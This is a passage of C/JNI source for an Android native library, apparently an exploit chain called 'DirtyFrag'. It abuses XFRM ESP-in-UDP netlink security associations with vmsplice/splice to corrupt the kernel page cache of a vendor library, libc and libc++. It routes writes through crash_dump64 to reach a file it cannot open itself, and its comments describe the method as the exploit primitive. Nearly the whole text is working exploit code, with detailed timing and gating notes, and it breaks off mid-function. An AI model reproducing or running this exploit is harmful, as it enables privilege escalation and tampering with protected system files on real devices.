#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <time.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <net/if.h>
#include <linux/if.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/xfrm.h>
#include <poll.h>
#include <sys/utsname.h>
#include <jni.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/system_properties.h>
#include <sys/xattr.h>
#include "logging.h"
#include "target_profile.h"
#include "dzif_generated_profile.h"
#include "sha256.h"

#ifndef UDP_ENCAP
#define UDP_ENCAP 100
#endif
#ifndef UDP_ENCAP_ESPINUDP
#define UDP_ENCAP_ESPINUDP 2
#endif
#ifndef SOL_UDP
#define SOL_UDP 17
#endif

jmethodID report_mid;

JNIEXPORT jint JNI_OnLoad(JavaVM* vm, void* reserved) {
    JNIEnv *env;
    (*vm)->GetEnv(vm, (void**) &env, JNI_VERSION_1_4);
    jclass clz = (*env)->FindClass(env, "org/lsposed/lspromise/DirtyFrag");
    report_mid = (*env)->GetMethodID(env, clz, "report", "(Ljava/lang/String;)V");
    return JNI_VERSION_1_4;
}

struct Reporter {
    JNIEnv *env;
    jobject obj;
};

static void report(struct Reporter *reporter, const char* msg) {
    if (!reporter) return;
    JNIEnv *env = reporter->env;
    jstring s = (*env)->NewStringUTF(env, msg);
    (*env)->CallVoidMethod(env, reporter->obj, report_mid, s);
    (*env)->ExceptionClear(env);
    (*env)->DeleteLocalRef(env, s);
}

#define REPORT(...) (reportfmt(reporter, __VA_ARGS__))
#define REPORTLN(fmt, ...) (reportfmt(reporter, fmt "\n" __VA_OPT__(,) __VA_ARGS__))

static void reportfmt(struct Reporter *reporter, const char *fmt, ...) __attribute__((__format__(printf, 2, 3)));
static void reportfmt(struct Reporter *reporter, const char *fmt, ...) {
    if (!reporter) return;
    va_list va;
    va_start(va, fmt);
    char buf[1024];
    vsnprintf(buf, sizeof(buf), fmt, va);
    report(reporter, buf);
}

#include "dfr_scm.h"

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";

static const char *target_lib_path = "/vendor/lib64/libstagefrighthw.so";

#define ENC_PORT         4500
#define SEQ_VAL          200
#define REPLAY_SEQ       100
#define PAYLOAD_LEN      128

/*
 * Fail-closed target gate (defined below); every page-cache corruption entry
 * point must pass it before touching a file.
 *
 * `artefacts` selects which pinned userspace artefacts are hashed (Gate B/F).
 * Each stage passes the artefact IT is about to write, and only that one: this
 * chain rewrites the vendor file, libc and libc++ in the page cache, so a stage
 * that re-hashed an artefact an earlier stage already patched would compare
 * against the pristine pinned digest and abort the chain on its own writes.
 * Scoping the check keeps every pinned artefact validated exactly once, while
 * it is still pristine, immediately before it is written - a hash mismatch
 * remains a hard, fail-closed refusal.
 */
#define DFR_ART_CRASHDUMP 0x1
#define DFR_ART_VENDOR    0x2
#define DFR_ART_LIBC      0x4
#define DFR_ART_LIBCXX    0x8
static int gate_target(struct Reporter *reporter, dfr_target_class *out_cls,
                       int artefacts);

/*
 * Gate G chokepoint. Every stage that writes to the page cache calls this, not
 * just the one that writes the module: on ZZIC the earlier writes exist only to
 * make the kernel load the module, so a load that can never be permitted makes
 * the whole chain pointless risk. Returns 0 to proceed, -1 to refuse.
 */
static int gate_module_policy(struct Reporter *reporter, dfr_target_class cls);
static void report_gate_cost(struct Reporter *reporter, const char *tag,
                             unsigned long long target_ns,
                             unsigned long long policy_ns);

static void put_attr(struct nlmsghdr *nlh, int type, const void *data, size_t len) {
    struct rtattr *rta = (struct rtattr *) ((char *) nlh + NLMSG_ALIGN(nlh->nlmsg_len));
    rta->rta_type = type;
    rta->rta_len = RTA_LENGTH(len);
    memcpy(RTA_DATA(rta), data, len);
    nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + RTA_ALIGN(rta->rta_len);
}

static int del_sa(int fd, uint32_t spi)
{
    char buffer[256];
    struct nlmsghdr *nlh = (struct nlmsghdr *)buffer;
    struct xfrm_usersa_id *sa_id;

    //LOGD("delete spi %x", spi);

    memset(buffer, 0, sizeof(buffer));
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*sa_id));
    nlh->nlmsg_type = XFRM_MSG_DELSA;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
    nlh->nlmsg_seq = 2;

    sa_id = (struct xfrm_usersa_id *)NLMSG_DATA(nlh);

    sa_id->daddr.a4 = inet_addr("127.0.0.1");;
    sa_id->spi = htonl(spi);
    sa_id->family = AF_INET;
    sa_id->proto = IPPROTO_ESP;

    if (send(fd, nlh, nlh->nlmsg_len, 0) < 0) {
        PLOGE("del_sa send");
        //close(fd);
        return -1;
    }
    char rbuf[4096];
    int n = recv(fd, rbuf, sizeof(rbuf), 0);
    if (n < 0) {
        PLOGE("del_sa recv");
        //close(fd);
        return -1;
    }
    struct nlmsghdr *rh = (struct nlmsghdr *) rbuf;
    if (rh->nlmsg_type == NLMSG_ERROR) {
        struct nlmsgerr *e = NLMSG_DATA(rh);
        if (e->error) {
            if (e->error != -EEXIST) {
                //LOGE("del_sa nlmsg err: %d", e->error);
            }
            //close(fd);
            return e->error;
        }
    }

    return 0;
}


static int add_xfrm_sa(uint32_t spi, uint32_t patch_seqhi) {
    int sk = socket(AF_NETLINK, SOCK_RAW, NETLINK_XFRM);
    if (sk < 0) {
        PLOGE("socket");
        return -1;
    }
    struct sockaddr_nl nl = {.nl_family = AF_NETLINK};
    if (bind(sk, (struct sockaddr *) &nl, sizeof(nl)) < 0) {
        PLOGE("bind");
        close(sk);
        return -1;
    }

    del_sa(sk, spi);

    char buf[4096] = {0};
    struct nlmsghdr *nlh = (struct nlmsghdr *) buf;
    nlh->nlmsg_type = XFRM_MSG_NEWSA;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
    nlh->nlmsg_pid = getpid();
    nlh->nlmsg_seq = 1;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(struct xfrm_usersa_info));

    struct xfrm_usersa_info *xs = (struct xfrm_usersa_info *) NLMSG_DATA(nlh);
    xs->id.daddr.a4 = inet_addr("127.0.0.1");
    xs->id.spi = htonl(spi);
    xs->id.proto = IPPROTO_ESP;
    xs->saddr.a4 = inet_addr("127.0.0.1");
    xs->family = AF_INET;
    xs->mode = XFRM_MODE_TRANSPORT;
    xs->replay_window = 0;
    xs->reqid = 0x1234;
    xs->flags = XFRM_STATE_ESN;
    xs->lft.soft_byte_limit = (uint64_t) -1;
    xs->lft.hard_byte_limit = (uint64_t) -1;
    xs->lft.soft_packet_limit = (uint64_t) -1;
    xs->lft.hard_packet_limit = (uint64_t) -1;
    xs->sel.family = AF_INET;
    xs->sel.prefixlen_d = 32;
    xs->sel.prefixlen_s = 32;
    xs->sel.daddr.a4 = inet_addr("127.0.0.1");
    xs->sel.saddr.a4 = inet_addr("127.0.0.1");

    {
        char alg_buf[sizeof(struct xfrm_algo_auth) + 32];
        memset(alg_buf, 0, sizeof(alg_buf));
        struct xfrm_algo_auth *aa = (struct xfrm_algo_auth *) alg_buf;
        strncpy(aa->alg_name, "hmac(sha256)", sizeof(aa->alg_name) - 1);
        aa->alg_key_len = 32 * 8;
        aa->alg_trunc_len = 128;
        memset(aa->alg_key, 0xAA, 32);
        put_attr(nlh, XFRMA_ALG_AUTH_TRUNC, alg_buf, sizeof(alg_buf));
    }
    {
        char alg_buf[sizeof(struct xfrm_algo) + 16];
        memset(alg_buf, 0, sizeof(alg_buf));
        struct xfrm_algo *ea = (struct xfrm_algo *) alg_buf;
        strncpy(ea->alg_name, "cbc(aes)", sizeof(ea->alg_name) - 1);
        ea->alg_key_len = 16 * 8;
        memset(ea->alg_key, 0xBB, 16);
        put_attr(nlh, XFRMA_ALG_CRYPT, alg_buf, sizeof(alg_buf));
    }
    {
        struct xfrm_encap_tmpl enc;
        memset(&enc, 0, sizeof(enc));
        enc.encap_type = UDP_ENCAP_ESPINUDP;
        enc.encap_sport = htons(ENC_PORT);
        enc.encap_dport = htons(ENC_PORT);
        enc.encap_oa.a4 = 0;
        put_attr(nlh, XFRMA_ENCAP, &enc, sizeof(enc));
    }
    {
        char esn_buf[sizeof(struct xfrm_replay_state_esn) + 4];
        memset(esn_buf, 0, sizeof(esn_buf));
        struct xfrm_replay_state_esn *esn = (struct xfrm_replay_state_esn *) esn_buf;
        esn->bmp_len = 1;
        esn->oseq = 0;
        esn->seq = REPLAY_SEQ;
        esn->oseq_hi = 0;
        esn->seq_hi = patch_seqhi;
        esn->replay_window = 32;
        put_attr(nlh, XFRMA_REPLAY_ESN_VAL, esn_buf, sizeof(esn_buf));
    }

    if (send(sk, nlh, nlh->nlmsg_len, 0) < 0) {
        PLOGE("send");
        close(sk);
        return -1;
    }
    char rbuf[4096];
    int n = recv(sk, rbuf, sizeof(rbuf), 0);
    if (n < 0) {
        PLOGE("recv");
        close(sk);
        return -1;
    }
    struct nlmsghdr *rh = (struct nlmsghdr *) rbuf;
    if (rh->nlmsg_type == NLMSG_ERROR) {
        struct nlmsgerr *e = NLMSG_DATA(rh);
        if (e->error) {
            if (e->error != -EEXIST)
                LOGE("nlmsg err: %d", e->error);
            close(sk);
            return e->error;
        }
    }
    close(sk);
    return 0;
}

#define BATCH 8

#define DEBUG_SPLICE_HELPER 0

/*
 * Where the native chain's time actually goes, split by phase.
 *
 * Boot ddf044b1 measured patch #2 at 2 326 ms for 1 648 four-byte writes -
 * 1.41 ms each - and patch #1 at 1.10 ms each. 63% of a 3 846 ms native chain
 * sits in one call site, and the owner's goal (finish before the keyguard is
 * drawn, measured at 16 351 ms) turns entirely on which PART of that 1.41 ms
 * is reducible.
 *
 * Three candidates, and only a measurement separates them: the two sockets,
 * bind, two setsockopt, connect and pipe that do_one_write builds and tears
 * down FOR EVERY FOUR BYTES and which are invariant across iterations; the
 * clone+execl(crash_dump64)+waitpid that use_helper adds, once per four bytes;
 * and the vmsplice/splice transfer, which is the primitive itself and is not
 * ours to make faster.
 *
 * This records the split and changes nothing else. Four clock_gettime calls
 * per write, a vDSO read of roughly 30 ns each, over 2 156 writes is under half
 * a millisecond on a 3 846 ms chain - below the run-to-run spread it measures.
 *
 * It is a DIAGNOSTIC and it must stay one: nothing reads these numbers to
 * decide anything, and a clock that fails leaves them at zero rather than
 * failing a patch. AGENTS.md 3.6.1 - a probe whose worst outcome is anything
 * but a useless reading is not a probe.
 */
struct WriteCost {
    unsigned long long setup_ns;   /* sockets + pipe: what hoisting would remove */
    unsigned long long helper_ns;  /* clone + execl(crash_dump64) + waitpid     */
    /*
     * The ONE-TIME descriptor-handoff attempt, kept apart from helper_ns.
     *
     * These were one field until 2026-12-23, seeded with the open and then
     * added to per write, on the reasoning that "the one exec is still helper
     * time, so WC h_us stays comparable with the boots that paid it 1 648
     * times". That was right while both quantities scaled with the write
     * count. Loop mode broke it: the open stayed constant while the per-write
     * cost fell by an order of magnitude, so the sum read as a per-write cost
     * that is mostly a fixed charge - and every "microseconds per round trip"
     * figure derived from it, including the ones in this repo's own records,
     * was inflated by it.
     *
     * Two facts, two values (AGENTS.md 3.7). The handoff is refused on this
     * firmware every boot (`HF fd=0`), so this number is what that refusal
     * costs, and nothing else measures it.
     */
    unsigned long long open_ns;
    unsigned long long total_ns;   /* the whole call, teardown included          */
    unsigned int n;                /* writes measured, so the mean is derivable  */
};

/* 0 when the clock cannot be read, which makes a lost measurement read as a
 * lost measurement instead of as a fast one. */
static unsigned long long dfr_now_ns(void) {
    struct timespec ts;
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) return 0;
    return (unsigned long long) ts.tv_sec * 1000000000ULL
            + (unsigned long long) ts.tv_nsec;
}

/* A span is only added when BOTH ends were read and did not go backwards. */
static void dfr_add_span(unsigned long long *acc, unsigned long long a,
                         unsigned long long b) {
    if (a != 0 && b > a) *acc += b - a;
}

/*
 * The invariant half of a write, opened once per patch instead of once per four
 * bytes.
 *
 * Boot 1574619d measured 2 156 writes costing 4 035 ms, of which 1 541 ms was
 * two sockets, a bind, two setsockopt, a connect, a pipe and their teardown -
 * 38% of the chain's native time spent rebuilding, 2 156 times, something that
 * depends on neither the offset nor the SPI. On the 1 648-write vendor patch it
 * was 1 221 ms by itself.
 *
 * ## Why reusing the pipe is safe, which is the only real question here
 *
 * The original code closed and recreated the pipe every write, and that is what
 * made a partial drain harmless: residue died with the pipe. Reused, residue
 * would be prepended to the NEXT write's ESP header and corrupt a page.
 *
 * It cannot happen, and the reason is an invariant rather than a hope: exactly
 * 24 + 16 bytes are ever put into this pipe per write, and the function returns
 * 0 only when the closing splice moved exactly 40. A return of 0 therefore
 * proves the pipe is empty. Every other outcome returns non-zero, and
 * `patch_file` closes the file and returns -1 on the first non-zero write - so
 * there is no "next write" after a short drain. The channel is torn down by its
 * owner on that path.
 *
 * That invariant is load-bearing. Anything that lets patch_file CONTINUE past a
 * failed write - a retry, a skip, a "log and carry on" - reintroduces the
 * corruption this comment says cannot happen, and it would do so silently,
 * because a poisoned page is not an error the write path can see.
 */
struct WriteChannel {
    int sk_recv;
    int sk_send;
    int pfd[2];
};

static void channel_close(struct WriteChannel *ch) {
    if (ch->pfd[0] >= 0) close(ch->pfd[0]);
    if (ch->pfd[1] >= 0) close(ch->pfd[1]);
    if (ch->sk_send >= 0) close(ch->sk_send);
    if (ch->sk_recv >= 0) close(ch->sk_recv);
    ch->sk_recv = ch->sk_send = ch->pfd[0] = ch->pfd[1] = -1;
}

static int channel_open(struct WriteChannel *ch) {
    ch->sk_recv = ch->sk_send = ch->pfd[0] = ch->pfd[1] = -1;
    ch->sk_recv = socket(AF_INET, SOCK_DGRAM, 0);
    if (ch->sk_recv < 0) {
        PLOGE("socket");
        return -1;
    }
    int one = 1;
    setsockopt(ch->sk_recv, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa_d = {
        .sin_family = AF_INET,
        .sin_port   = htons(ENC_PORT),
        .sin_addr   = {inet_addr("127.0.0.1")},
    };
    if (bind(ch->sk_recv, (struct sockaddr *) &sa_d, sizeof(sa_d)) < 0) {
        PLOGE("bind");
        goto fail;
    }
    int encap = UDP_ENCAP_ESPINUDP;
    if (setsockopt(ch->sk_recv, IPPROTO_UDP, UDP_ENCAP, &encap, sizeof(encap)) < 0) {
        PLOGE("setsockopt");
        goto fail;
    }
    ch->sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (ch->sk_send < 0) {
        PLOGE("socket2");
        goto fail;
    }
    if (connect(ch->sk_send, (struct sockaddr *) &sa_d, sizeof(sa_d)) < 0) {
        PLOGE("connect");
        goto fail;
    }
    if (pipe(ch->pfd) < 0) {
        ch->pfd[0] = ch->pfd[1] = -1;
        PLOGE("pipe");
        goto fail;
    }
    return 0;
fail:
    channel_close(ch);
    return -1;
}

/*
 * A helper kept alive for the whole patch, served one write per round trip.
 *
 * WHY THIS EXISTS. The vendor file cannot be opened from this domain
 * (AGENTS.md 3.3), so its words go through crash_dump64. That cost one
 * clone+execl+waitpid per FOUR BYTES - 1 648 of them for the vendor patch, and
 * it is the chain's dominant cost and, worse, its whole variance: 502 us per
 * exec on a cool device (827 ms), 700 us (1 155 ms) and 1 298 us hot
 * (2 140 ms, 81% of native_ms). No reduction elsewhere stabilises that while
 * the execs are in the path.
 *
 * WHY NOT THE DESCRIPTOR HANDOFF. helper_open_target() asks for the descriptor
 * itself, which would be cheaper still, and the target firmware REFUSES it:
 * boots 9fad602e and 5ed57e98 both read `HF rm=0 st=256 cl=0`. An inherited
 * pipe is not refused - splice mode has always used one - so this route needs
 * no unix socket at all.
 *
 * THE ORDERING THE EXEC USED TO PROVIDE. waitpid(2) was what guaranteed the
 * helper's 16 bytes were in the pipe before the parent spliced 40 out of it. A
 * loop has no exit per write, so the helper answers one byte per write and the
 * parent blocks on it. Nothing may drain the pipe without that byte: the
 * alternative is a drain of 24 bytes plus however far the kernel had got,
 * written into the page cache, reported as a success. That is the one failure
 * this whole file is arranged to prevent (AGENTS.md 2, 3.4).
 *
 * LIFECYCLE. The helper exits when the parent closes ctrl_w, which it reads as
 * EOF - so a parent that dies does not leave a process blocked on a read
 * holding the vendor file open. For that to hold, the parent's own copies of
 * the helper's ends must be closed before the loop begins, and the child's
 * copies of the parent's ends before the exec.
 */
struct HelperLoop {
    int pid;
    int ctrl_w;  /* the parent writes an 8-byte offset here */
    int ack_r;   /* and blocks for the helper's one-byte answer */
};

static void helper_loop_close(struct HelperLoop *hl) {
    /* ctrl_w first and always: it is what ends the helper. Closing ack_r first
     * would leave it blocked writing an answer nobody will read. */
    if (hl->ctrl_w >= 0) {
        close(hl->ctrl_w);
        hl->ctrl_w = -1;
    }
    if (hl->ack_r >= 0) {
        close(hl->ack_r);
        hl->ack_r = -1;
    }
    if (hl->pid > 0) {
        int status = 0;
        TEMP_FAILURE_RETRY(waitpid(hl->pid, &status, 0));
        hl->pid = -1;
    }
}

/*
 * Returns 0 with hl populated, or -1 to mean "use the per-write exec".
 *
 * Every failure is that and never a refusal, for helper_open_target()'s
 * reason: the fallback is the proven path, the bytes written are identical
 * either way, and this decides a cost rather than a permission (AGENTS.md 2).
 */
static int helper_loop_start(const struct WriteChannel *ch,
                             struct HelperLoop *hl) {
    hl->pid = -1;
    hl->ctrl_w = hl->ack_r = -1;

    int ctrl[2] = {-1, -1};
    int ack[2] = {-1, -1};
    if (pipe(ctrl) < 0) {
        PLOGE("pipe for loop mode (ctrl)");
        return -1;
    }
    if (pipe(ack) < 0) {
        PLOGE("pipe for loop mode (ack)");
        close(ctrl[0]);
        close(ctrl[1]);
        return -1;
    }

    int pid = syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) {
        PLOGE("clone for loop mode");
        close(ctrl[0]); close(ctrl[1]);
        close(ack[0]); close(ack[1]);
        return -1;
    } else if (pid == 0) {
        /*
         * CLONE_VM shares memory, not the descriptor table, so every close
         * here is the child's own and the parent keeps its ends. CLONE_VFORK
         * suspends the parent until the exec, which is what makes using its
         * stack safe - the same pattern the per-write path has always used.
         *
         * The parent's ends go FIRST. A copy of ctrl[1] left open in this
         * table would be a writer on the control pipe, so the helper's read
         * would never see EOF and it would outlive the patch holding the
         * vendor file open.
         */
        close(ctrl[1]);
        close(ack[0]);
        /*
         * Each source is moved clear of 0..2 before anything is duped down.
         * A source that already sat in the target range would be clobbered by
         * an earlier dup2 - unlikely here, since pipe(2) returns the lowest
         * free descriptor and 0..2 are taken in this process, but an ordering
         * bug in this spot writes to the wrong descriptor rather than failing.
         */
        int c0 = fcntl(ctrl[0], F_DUPFD, 10);
        int c1 = fcntl(ch->pfd[1], F_DUPFD, 10);
        int c2 = fcntl(ack[1], F_DUPFD, 10);
        if (c0 < 0 || c1 < 0 || c2 < 0) {
            _exit(1);
        }
        if (dup2(c0, 0) < 0 || dup2(c1, 1) < 0 || dup2(c2, 2) < 0) {
            _exit(1);
        }
        execl(kCrashDump, "crashdump64", "loop", target_lib_path, NULL);
        /* A return from execl in a CLONE_VM child must not fall through into
         * the parent's code, which is why this is _exit and not a return. */
        _exit(1);
    }

    /*
     * The parent's copies of the HELPER's ends, closed now. ack[1] especially:
     * while the parent holds a writer on the acknowledgement pipe, a dead
     * helper leaves the parent's read blocked instead of returning EOF, and a
     * bounded failure is the entire point of reading it.
     */
    close(ctrl[0]);
    close(ack[1]);
    hl->pid = pid;
    hl->ctrl_w = ctrl[1];
    hl->ack_r = ack[0];
    return 0;
}

/*
 * One round trip: hand the offset over and wait to be told the 16 bytes landed.
 *
 * Returns 0 only on an explicit 'S'. A short write, a short read, an EOF (the
 * helper died) or any other answer returns -1, and patch_file() turns that into
 * an abort before the pipe is drained.
 */
static int helper_loop_write(const struct HelperLoop *hl, off_t offset) {
    off64_t off = (off64_t) offset;
    ssize_t w = TEMP_FAILURE_RETRY(write(hl->ctrl_w, &off, sizeof(off)));
    if (w != (ssize_t) sizeof(off)) {
        PLOGE("loop mode: ctrl write %zd", w);
        return -1;
    }
    char ack = 0;
    ssize_t r = TEMP_FAILURE_RETRY(read(hl->ack_r, &ack, 1));
    if (r != 1) {
        LOGE("loop mode: no acknowledgement (read=%zd)", r);
        return -1;
    }
    if (ack != 'S') {
        LOGE("loop mode: helper reported 0x%02x, not success", (unsigned) ack);
        return -1;
    }
    return 0;
}

static int do_one_write_inner(const struct WriteChannel *ch,
                              const struct HelperLoop *hl, int file_fd,
                              off_t offset, uint32_t spi, int use_helper,
                              struct WriteCost *cost) {
    int ret = -1;

    uint8_t hdr[24];
    *(uint32_t *) (hdr + 0) = htonl(spi);
    *(uint32_t *) (hdr + 4) = htonl(SEQ_VAL);
    memset(hdr + 8, 0xCC, 16);

    struct iovec iov_h = {.iov_base = hdr, .iov_len = sizeof(hdr)};
    if (vmsplice(ch->pfd[1], &iov_h, 1, 0) != (ssize_t) sizeof(hdr)) {
        PLOGE("vmsplice");
        goto out;
    }
    off_t off = offset;
    ssize_t s;
    /*
     * A live loop helper DOMINATES use_helper. It is only ever non-NULL when
     * the caller asked for the helper and the loop started, and in that state
     * file_fd is -1 - so letting the exec branch or the direct splice run here
     * would splice from a closed descriptor. use_helper is left untouched
     * rather than cleared, so that if this ever runs with hl == NULL the
     * proven exec path is still what happens.
     */
    if (hl) {
        const unsigned long long t_helper = cost ? dfr_now_ns() : 0;
        if (helper_loop_write(hl, off) < 0) {
            LOGE("loop helper failed at off=0x%lx", (long) off);
            goto out;
        }
        s = 16;
        /* Counted in the same accumulator as the execs it replaces, so WC
         * h_us stays comparable with the boots that paid 1 648 of them. */
        if (cost) dfr_add_span(&cost->helper_ns, t_helper, dfr_now_ns());
    } else if (use_helper) {
        s = -1;
#if DEBUG_SPLICE_HELPER
        int logpipe[2] = {-1,-1};
        if (pipe(logpipe) < 0) {
            PLOGE("make log pipe");
            goto out;
        }
#endif
        char buf2[18];
        snprintf(buf2, sizeof(buf2), "%lu", off);

        const unsigned long long t_helper = cost ? dfr_now_ns() : 0;
        int pid = syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
        if (pid < 0) {
            PLOGE("vfork");
            goto out_close_logpipe;
        } else if (pid == 0) {
#if DEBUG_SPLICE_HELPER
            close(logpipe[0]);
            if (logpipe[1] != 0 && dup2(logpipe[1], 0) < 0) {
                PLOGE("dup logpipe");
            }
            close(logpipe[1]);
#endif
            if (ch->pfd[1] != 1 && dup2(ch->pfd[1], 1) < 0) {
                PLOGE("setfd");
                _exit(1);
            }
            execl(kCrashDump, "crashdump64", buf2, target_lib_path, NULL);
            _exit(1);
        } else {
            //LOGD("pid: %d", pid);
#if DEBUG_SPLICE_HELPER
            close(logpipe[1]);
            logpipe[1] = -1;
#endif
            int status;
            if (TEMP_FAILURE_RETRY(waitpid(pid, &status, 0)) < 0) {
                PLOGE("waitpid");
                goto out_close_logpipe;
            }
            if (!(WIFEXITED(status) && WEXITSTATUS(status) == 0)) {
                LOGE("not return success: status=%x signaled=%d ret=%d", status, WIFSIGNALED(status), WEXITSTATUS(status));
#if DEBUG_SPLICE_HELPER
                struct pollfd pollfds = {.fd = logpipe[0], .events = POLLIN, .revents = 0};
                for (;;) {
                    if (TEMP_FAILURE_RETRY(poll(&pollfds, 1, 0)) < 0) {
                        PLOGE("no events");
                        break;
                    }

                    if (pollfds.revents & ~POLLIN) {
                        LOGE("has other events than pollin: %x", pollfds.revents);
                        break;
                    }

                    char logbuf[64];
                    ssize_t rd = read(logpipe[0], logbuf, sizeof(logbuf));
                    if (rd < 0) {
                        PLOGE("rd");
                        break;
                    }

                    char outbuf[64*2+16];
                    char *p = outbuf;
                    for (ssize_t j = 0; j < rd; j++) {
                        snprintf(p, outbuf + sizeof(outbuf) - p, "%02x", logbuf[j]);
                        p += strlen(p);
                    }
                    LOGD("log buf: %s", outbuf);
                }
                goto out_close_logpipe;
#endif
            }
        }
        s = 16;
        /* Only the success path is accumulated: a failed helper aborts the
         * whole patch, so its cost is not part of a chain's duration. */
        if (cost) dfr_add_span(&cost->helper_ns, t_helper, dfr_now_ns());

        out_close_logpipe:
#if DEBUG_SPLICE_HELPER
        if (logpipe[0] >= 0) close(logpipe[0]);
        if (logpipe[1] >= 0) close(logpipe[1]);
#endif
        if (s != 16) {
            LOGE("splicehelper error");
            goto out;
        }
    } else {
        s = splice(file_fd, &off, ch->pfd[1], NULL, 16, SPLICE_F_MOVE);
        if (s != 16) {
            PLOGE("splice %zu", s);
        }
    }
    s = splice(ch->pfd[0], NULL, ch->sk_send, NULL, 24 + 16, SPLICE_F_MOVE);
    /* still proceed regardless of splice rc — kernel may have already
     * decrypted the page in the time between splice and recv */
    // we may not need this.
    // usleep(150 * 1000);

    ret = s == 40 ? 0 : -1;

out:
    /* Nothing to close: the channel outlives the write and its owner tears it
     * down. See the invariant on struct WriteChannel for why a non-zero return
     * must abort the patch rather than continue writing on this pipe. */
    return ret;
}

/*
 * Times the whole call, including the teardown the labels above perform.
 *
 * A wrapper rather than an accumulate-at-every-label, because there are four
 * exit paths and the one that matters is the success path: an edit that adds a
 * fifth label would silently stop counting, which is the measurement-shaped
 * version of a gate enforced in one entry point (AGENTS.md 3.2).
 */
static int do_one_write(const struct WriteChannel *ch,
                        const struct HelperLoop *hl, int file_fd, off_t offset,
                        uint32_t spi, int use_helper, struct WriteCost *cost) {
    const unsigned long long t0 = cost ? dfr_now_ns() : 0;
    int ret = do_one_write_inner(ch, hl, file_fd, offset, spi, use_helper, cost);
    if (cost && ret == 0) {
        dfr_add_span(&cost->total_ns, t0, dfr_now_ns());
        cost->n++;
    }
    return ret;
}

/*
 * Ask the helper, ONCE, to open the vendor file and hand the descriptor back.
 *
 * This replaces 1 648 clone+execl+waitpid round trips with one. See dfr_scm.h
 * for the measurement that justified it (827 ms cool, 1 893 ms hot) and for why
 * the descriptor is passed rather than the splices batched - the short version
 * is that batching would have moved the exploit primitive into freestanding
 * code nothing can execute offline, and this moves nothing.
 *
 * `target_lib_path` and not the caller's `path` on purpose: the only
 * use_helper call passes the literal "[vendorfile]" as a label, because the
 * helper has always opened the global itself. Taking `path` here would quietly
 * change which file is opened the first time those two differ.
 *
 * Returns a descriptor, or -1 to mean "use the per-write exec". Every failure
 * is that, never a refusal: the fallback is the proven path, the bytes written
 * are identical either way, and `fd use` between crash_dump64 and this domain
 * is not knowable from here (AGENTS.md 2 - this decides a cost, not a
 * permission).
 */
static int helper_open_target(struct Reporter *reporter) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) < 0) {
        PLOGE("socketpair for fd mode");
        return -1;
    }
    int pid = syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) {
        PLOGE("clone for fd mode");
        close(sv[0]);
        close(sv[1]);
        return -1;
    } else if (pid == 0) {
        /* CLONE_VM shares memory, not the descriptor table, so this close is
         * the child's own. CLONE_VFORK keeps the parent suspended until the
         * exec, which is what makes using its stack here safe - the same
         * pattern the per-write path has always used. */
        close(sv[0]);
        if (sv[1] != 1 && dup2(sv[1], 1) < 0) {
            _exit(1);
        }
        execl(kCrashDump, "crashdump64", "fd", target_lib_path, NULL);
        _exit(1);
    }
    close(sv[1]);
    int status = 0;
    TEMP_FAILURE_RETRY(waitpid(pid, &status, 0));

    struct dfr_msghdr msg;
    struct dfr_iovec iov;
    __attribute__((aligned(8))) char cbuf[DFR_CMSG_SPACE];
    char byte = 0;
    memset(cbuf, 0, sizeof(cbuf));
    memset(&msg, 0, sizeof(msg));
    iov.iov_base = &byte;
    iov.iov_len = 1;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = cbuf;
    msg.msg_controllen = DFR_CMSG_SPACE;

    long r = syscall(__NR_recvmsg, sv[0], &msg, 0);
    int fd = -1;
    if (r == 1) {
        /* The descriptor arriving is the evidence, not the exit status: a
         * helper that sent and then exited oddly still handed over a working
         * descriptor, and one that exited 0 having sent nothing did not. */
        fd = dfr_scm_extract(cbuf, msg.msg_controllen);
    }
    if (fd < 0) {
        LOGW("fd mode got no descriptor: recvmsg=%ld status=%x controllen=%lu",
             r, status, (unsigned long) msg.msg_controllen);
        /*
         * The same three numbers through the reporter, not only logcat.
         *
         * `HF fd=0` says the fast path was not taken and cannot say why, and
         * the logcat of a boot collected two minutes later has usually rotated
         * these lines out - which is how the WRITECOST numbers were lost once
         * already. A fallback whose cause is unreadable is a fallback nobody
         * can tell from a denied `fd use`.
         */
        REPORTLN("HF rm=%ld", r);
        REPORTLN("HF st=%u", (unsigned) status);
        REPORTLN("HF cl=%lu", (unsigned long) msg.msg_controllen);
    }
    close(sv[0]);
    return fd;
}

static int patch_file(const char *path, char *addr, size_t len, size_t foff, int beginspi, int use_helper, struct Reporter *reporter) {
    int file_fd;
    /*
     * The loop's own notion of whether it must exec, which is NOT the caller's
     * any more: a patch asked for with use_helper=1 runs the ordinary splice
     * path once the helper has handed a descriptor over. Kept as a separate
     * variable so the fallback is byte-for-byte the old behaviour rather than a
     * reinterpretation of the parameter.
     */
    int loop_helper = use_helper;
    unsigned long long helper_open_ns = 0;
    if (use_helper) {
        const unsigned long long t_open = dfr_now_ns();
        file_fd = helper_open_target(reporter);
        helper_open_ns = 0;
        dfr_add_span(&helper_open_ns, t_open, dfr_now_ns());
        if (file_fd >= 0) {
            loop_helper = 0;
            REPORTLN("HF fd=1");
        } else {
            REPORTLN("HF fd=0");
        }
    } else {
